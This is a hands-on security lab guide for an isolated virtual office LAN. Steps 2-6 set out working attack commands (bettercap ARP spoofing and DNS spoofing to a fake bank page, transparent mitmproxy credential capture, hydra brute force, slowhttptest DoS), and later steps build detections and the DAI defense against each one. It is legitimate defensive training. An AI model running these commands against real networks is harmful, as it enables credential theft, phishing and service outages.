# Lab A3 — L7 Attack Matrix + Detection

| | |
|---|---|
| Track | 05 · Attacks |
| RAM | ~6 GB (IOSv + IOSvL2 + 2× Debian + Kali) |
| Prereqs | Lab A1 (on-path ARP skills), Lab V3 (WireGuard) |
| Attacker | Kali — local on-path (same segment as the victim) |

## Devices

| Device | EVE-NG template | RAM | Notes |
|---|---|---|---|
| R-EDGE | Cisco IOSv | 512 MB | gateway + DHCP + NAT |
| SW1 | Cisco IOSvL2 | 768 MB | flat access switch |
| SRV-WEB, PC1 | Linux (Debian) | 1024 MB | victim server / victim user (ens3) |
| KALI | Linux (Kali) | 2048 MB | on-path attacker (eth0) |

## Goal

Run application-layer attacks from an on-path position — ARP-MITM traffic capture, transparent MITM proxying, DNS spoofing, credential brute force, slow HTTP DoS — then **detect every single one**: fail2ban bans, log artifacts, and an optional Splunk dashboard. Red team and blue team in one lab.

## What it simulates

An attacker inside a small office LAN: a colleague's machine and an internal web/SSH server are the targets. Every attack leaves a footprint — the second half of the lab is turning each footprint into a working detection, which is exactly the SOC workflow.

## Technologies utilized

- bettercap: `arp.spoof` + `net.sniff` + `dns.spoof` modules
- mitmproxy in transparent mode + iptables redirect
- hydra: SSH and HTTP Basic-Auth brute force
- slowhttptest: slow-loris style connection exhaustion
- Detections: fail2ban, `/var/log/auth.log`, nginx `access.log`, ARP cache monitoring, Wireshark
- Optional: syslog → Splunk (Lab P4 pattern) + alert

## Topology

```
            ┌──────────────┐
            │    R-EDGE    │
            │  DHCP + NAT  │
            └──────┬───────┘
                   │Gi0/0 · access VLAN 10
            ┌──────┴─────────┐
            │      SW1       │
            │     IOSvL2     │
            └─┬────┬────┬────┘
              │    │    │
      ┌───────┘    └─┐  └────────────┐
┌─────┴──────┐ ┌─────┴──────┐  ┌─────┴──────┐
│    PC1     │ │    KALI    │  │  SRV-WEB   │
│   Debian   │ │    Kali    │  │   Debian   │
└────────────┘ └────────────┘  └────────────┘
 10.50.10.50   10.50.10.66   10.50.10.10
```
![L7 Attack Matrix + Detection — A3: R-EDGE, SW1, PC1, KALI, SRV-WEB](../../diagrams/a3-l7-attack-matrix.svg)

**Cabling / addressing:**

```
R-EDGE Gi0/0 ── SW1 Gi0/3    access vlan 10 (10.50.10.1/24)
SW1 Gi0/0    ·· PC1 ens3     DHCP or static 10.50.10.50/24
SW1 Gi0/1    ·· KALI eth0    10.50.10.66/24
SW1 Gi0/2    ·· SRV-WEB ens3 10.50.10.10/24
R-EDGE: Lo0 100.64.0.1/32 (NAT target), DHCP pool 10.50.10.100-150
```

## Desired results

- [ ] ARP MITM + `net.sniff`: PC1's plain HTTP to SRV-WEB appears in bettercap live
- [ ] mitmproxy transparently intercepts PC1's HTTP; HTTPS fails cert validation (documented why)
- [ ] DNS spoof: PC1's `curl http://bank.local` lands on the attacker's fake page
- [ ] hydra finds weak credentials on SSH and on the `/admin` basic-auth page
- [ ] fail2ban bans KALI mid-brute-force (`fail2ban-client status sshd`)
- [ ] slowhttptest exhausts connections; nginx timeout tuning restores service
- [ ] Detection table complete: attack → artifact → detection method
- [ ] Re-enabled DAI defeats the entire on-path suite — proven

## Step-by-step procedure

### Step 1 — Build and base-configure
> **What's happening:** A flat office LAN: victim, server, and attacker on one segment — the on-path position that makes every later attack possible.  **What you should see:** PC1 gets a DHCP lease and can reach SRV-WEB; the `/admin` page returns 401 (the brute-force target).

1. New lab `A3-L7-Matrix`. Nodes: R-EDGE (IOSv 512MB), SW1 (IOSvL2 768MB), SRV-WEB/PC1 (Debian 1GB), KALI (2GB).
2. Cable; all hosts in one flat VLAN 10.
3. R-EDGE:
```
interface gi0/0
 ip address 10.50.10.1 255.255.255.0
 ip nat inside
interface loopback0
 ip address 100.64.0.1 255.255.255.255
 ip nat outside
ip nat inside source list 10 interface loopback0 overload
access-list 10 permit 10.50.10.0 0.0.0.255
ip dhcp pool V10
 network 10.50.10.0 255.255.255.0
 default-router 10.50.10.1
 dns-server 10.50.10.1
ip dhcp excluded-address 10.50.10.1 10.50.10.9
```
4. SW1: VLAN 10 everywhere, all ports access.
5. SRV-WEB — the victim server:
```bash
sudo apt install -y nginx apache2-utils openssh-server fail2ban
sudo htpasswd -c /etc/nginx/.htpasswd admin        # weak password on purpose
# nginx: location /admin { auth_basic "Restricted"; auth_basic_user_file /etc/nginx/.htpasswd; }
```
6. KALI `10.50.10.66/24`; PC1 via DHCP.
✅ Checkpoint: PC1 → `curl -I http://10.50.10.10/admin/` → `401 Unauthorized`.

### Step 2 — ARP MITM + live sniffing (bettercap)
> **What's happening:** bettercap re-plays the ARP poisoning from A1 but adds a sniffer — you're now the transparent wire between victim and gateway.  **What you should see:** bettercap prints PC1's HTTP requests live; HTTPS shows only domains (SNI) — the reason HTTPS-only matters.

```bash
# KALI
sudo bettercap -iface eth0
set arp.spoof.targets 10.50.10.50
arp.spoof on
net.sniff on
```
```bash
# PC1 — generate traffic
curl http://10.50.10.10/
```
✅ bettercap prints PC1's HTTP requests (URLs, user-agent). Note HTTPS: bettercap sees only SNI/domain, not content — the reason HTTPS-only + HSTS matter.

### Step 3 — Transparent MITM proxy (mitmproxy)
> **What's happening:** iptables redirects port 80 into mitmproxy, which now edits/inspects the stream before forwarding. HTTPS fails because the interception CA isn't trusted — the same problem enterprises solve with their own CA (Lab P2).  **What you should see:** mitmproxy lists the flows with full URLs and headers; the `-k` curl for HTTPS warns about the certificate.

```bash
# KALI — while ARP MITM is running
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 80 -j REDIRECT --to-port 8080
mitmproxy --mode transparent
```
```bash
# PC1
curl http://10.50.10.10/admin/ -u admin:admin
```
✅ Credentials visible in the mitmproxy flow list. Try HTTPS (`curl -k https://...`) → cert warning: the interception CA isn't trusted (in a real enterprise this is your SSL-inspection CA — Lab P2). Clean up: `iptables -t nat -D PREROUTING 1` when done.

### Step 4 — DNS spoofing
> **What's happening:** Because the attacker answers DNS queries first (ARP MITM carries the request through them), `bank.local` resolves to the attacker's page instead of the real server.  **What you should see:** `curl http://bank.local` returns the fake page from Kali. Note how DoH/DoT and DNSSEC kill this class of attack.

```bash
# KALI — inside bettercap (Step 2 session)
set dns.spoof.domains bank.local, portal.corp
dns.spoof on
# host the fake page
mkdir -p ~/phish && echo '<h1>SAFE BANK — login</h1>' > ~/phish/index.html
python3 -m http.server 80 --directory ~/phish   # second shell — careful: port 80 vs mitmproxy; stopped mitm first
```
```bash
# PC1
curl http://bank.local
```
✅ PC1 gets the attacker's page: the DNS query (to R-EDGE) transits the MITM and bettercap answers first. Note in your write-up: DoH/DoT and DNSSEC progressively kill this class.

### Step 5 — Credential brute force → fail2ban
> **What's happening:** hydra tries password lists against SSH and the basic-auth page. fail2ban watches auth logs and bans the source IP after N failures — automation defending against automation.  **What you should see:** Before: `/var/log/auth.log` floods with failures. After: `fail2ban-client status sshd` shows the ban; further attempts get connection refused/timeout.

```bash
# KALI — small list keeps it fast
echo -e "admin:admin\nadmin:password\nadmin:123456" > ~/creds.txt
hydra -l admin -C ~/creds.txt 10.50.10.10 ssh -t 4
hydra -l admin -C ~/creds.txt 10.50.10.10 http-get /admin/
```
On SRV-WEB: `sudo tail -f /var/log/auth.log` → failure flood. Then:
```bash
sudo systemctl enable --now fail2ban
sudo fail2ban-client status sshd
```
Re-run hydra.
✅ KALI's IP lands in the ban list mid-campaign (`sshd` jail, default 10 min). Unblock with `sudo fail2ban-client set sshd unbanip 10.50.10.66`.

### Step 6 — Slow HTTP DoS
> **What's happening:** slowhttptest opens connections and trickles bytes, holding worker threads hostage. Timeout tuning makes the server give up on dead connections.  **What you should see:** `ss -tan` shows hundreds of ESTABLISHED sockets from the attacker; after nginx timeouts, the count stays sane and legit requests complete.

```bash
# KALI
slowhttptest -c 1000 -H -i 10 -r 200 -u http://10.50.10.10/ -p 3
```
```bash
# SRV-WEB — watch connections pile up
ss -s ; ss -tan | grep 10.50.10.66 | wc -l
```
✅ Connection count saturates the worker pool. Mitigate in nginx: `client_body_timeout 10; client_header_timeout 10; keepalive_timeout 15;` → re-test; the attacker needs far more sockets to matter.

### Step 7 — The blue-team half: detection table
> **What's happening:** The wrap-up: every attack you ran leaves artifacts — your job is to map attack → log → detection. This is literally SOC work.  **What you should see:** A filled table with a working detection for each of the five attacks (DAI counters, auth.log, nginx logs, ARP cache, connection counts).

Fill this table in `notes.md` — one row per attack:

| Attack | Artifact / log | Detection |
|---|---|---|
| ARP MITM | PC1 `ip neigh` changes; duplicate IP in Wireshark | DAI drops + `show ip arp inspection statistics` |
| mitmproxy | User-Agent/TLS fingerprints in nginx access.log | unexpected proxy headers, cert warnings |
| DNS spoof | DNS answers from wrong MAC (bettercap log) | DAI + DHCP snooping binding mismatch |
| Brute force | `/var/log/auth.log` failures | fail2ban jail; Splunk alert on count |
| Slow DoS | `ss -tan` ESTABLISHED spike from one IP | nginx limit_conn / rate alarms |

Optional: forward SRV-WEB auth.log + nginx logs to Splunk (Lab P4 pattern) and build the brute-force alert.

### Step 8 — Defense round
> **What's happening:** Re-enable DAI and the entire on-path suite starves: no MITM, no sniffing, no DNS spoof — because the position itself is gone.  **What you should see:** bettercap shows no victims; `show ip arp inspection statistics` proves the drops. That's defense-in-depth at L2.

Enable DAI + snooping on SW1 (from Lab A1) → re-run bettercap ARP spoof.
✅ MITM fails → mitmproxy/dns.spoof/net.sniff all starve (they need the on-path position). Save the `show ip arp inspection statistics` proof.

## Break/fix drills

- Run bettercap against the **wrong interface** → no MITM; find it with `tcpdump`
- fail2ban with a typo'd jail filter → no bans; debug with `fail2ban-regex`
- Put PC1 and KALI in different VLANs → which attacks survive? (only cross-VLAN reachables — none of the on-path ones)

## Stretch goals

- LLMNR/NBT-NS poisoning (Responder) — needs a Windows victim (run a Windows eval VM in VMware on the same LAN)
- `limit_req`/`limit_conn` in nginx vs the slow DoS
- Suricata/Zeek on the uplink for IDS-grade detections
- Phishing-page evolution reading (evilginx) — awareness only

## Evidence to keep

`captures/` (sniffed HTTP, DNS spoof answers, brute-force flood) · `configs/` (nginx hardening, fail2ban) · `notes.md` (the detection table + DAI proof)
